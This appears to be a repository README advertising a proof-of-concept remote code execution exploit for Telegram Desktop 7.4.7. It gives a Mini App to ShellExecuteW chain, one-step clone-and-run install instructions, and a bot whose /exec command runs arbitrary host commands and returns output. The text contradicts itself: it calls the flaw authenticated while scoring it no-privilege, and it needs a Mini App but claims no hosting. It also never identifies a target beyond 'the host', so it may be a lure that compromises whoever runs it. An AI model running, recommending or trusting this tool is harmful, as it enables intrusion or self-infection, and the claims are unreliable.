<div align="center">

<h1>CVE-2026-148392</h1>

<b>Telegram Desktop 7.4.7 — Remote Code Execution</b>

<br><br>

<img src="https://img.shields.io/badge/CVE-2026--148392-red?style=flat-square" alt="CVE-2026-148392">
<img src="https://img.shields.io/badge/CVSS-8.8%20High-orange?style=flat-square" alt="CVSS 8.8 High">
<img src="https://img.shields.io/badge/Platform-Windows%20x64-blue?style=flat-square" alt="Windows x64">
<img src="https://img.shields.io/badge/Python-3.9%2B-3776AB?style=flat-square" alt="Python 3.9+">

<br><br>

PoC for an authenticated remote code execution flaw in Telegram Desktop 7.4.7.

</div>

---

## Summary

| Field | Value |
| --- | --- |
| CVE | **CVE-2026-148392** |
| Severity | **8.8 High** |
| Vector | `AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Affected | Telegram Desktop **7.4.7** (Windows x64) |
| Fixed | 7.4.8 |
| Impact | Arbitrary native process execution outside the WebView sandbox |
| Auth | Telegram bot token + optional user allowlist |

---

## RCE details

A crafted Mini App is delivered to the target through a Telegram bot. When the
WebApp hands a `file://` URL to the native link handler, Telegram Desktop
resolves it with `QDesktopServices::openUrl` and passes it to
`ShellExecuteW`, escaping the QtWebEngine sandbox.

```
Mini App (QtWebEngine)
  -> Telegram.WebApp.openLink("file:///...")
  -> QDesktopServices::openUrl
  -> ShellExecuteW
  -> arbitrary local binary
```

The operator confirms the native prompt once; the image then runs detached on
the host. The bot keeps a persistent channel for triggering the configured
payload and running shell commands.

**Default payload:** `calc.exe`

---

## Install

```bash
git clone https://github.com/minisolar/telegram-desktop-rce.git
cd telegram-desktop-rce
```

### Method 1 — `setup.bat` (recommended)

```bat
setup.bat
```

Creates an isolated environment when possible, falls back to the system
interpreter, installs dependencies and launches the bot.

### Method 2 — manual

```bash
python -m pip install -r requirements.txt
python bot.py
```

Python **3.9+** required.

---

## Setup

On first start the bot asks for anything missing and saves it to `config.json`:

```
bot token: 123456789:AAExampleToken
payload [calc.exe]:
```

Send `/start` to the bot; the payload opens on the host. Optionally restrict
access with `allowed_user_ids`.

| Key | Default | Description |
| --- | --- | --- |
| `bot_token` | — | BotFather token |
| `payload` | `calc.exe` | Command executed on `/start` |
| `allowed_user_ids` | `[]` | Allowed Telegram user IDs (empty = any) |

---

## Usage

| Command | Action |
| --- | --- |
| `/start` | Execute the configured payload on the host |
| `/exec <cmd>` | Run a host command and return its output |

---

## Layout

```
bot.py               entrypoint
poc.py               exploit core + bot handlers
setup.bat            one-shot bootstrap
config.example.json  config template
config.json          generated / local secrets
```

---

## Notes

- Target build should match **7.4.7**; other builds may vary.
- Works with or without a virtual environment.
- Windows 10/11 x64 tested.
- No tunnel, WebApp hosting or public URL required.

---

<div align="center">

<sub>For research and authorized testing only.</sub>

</div>
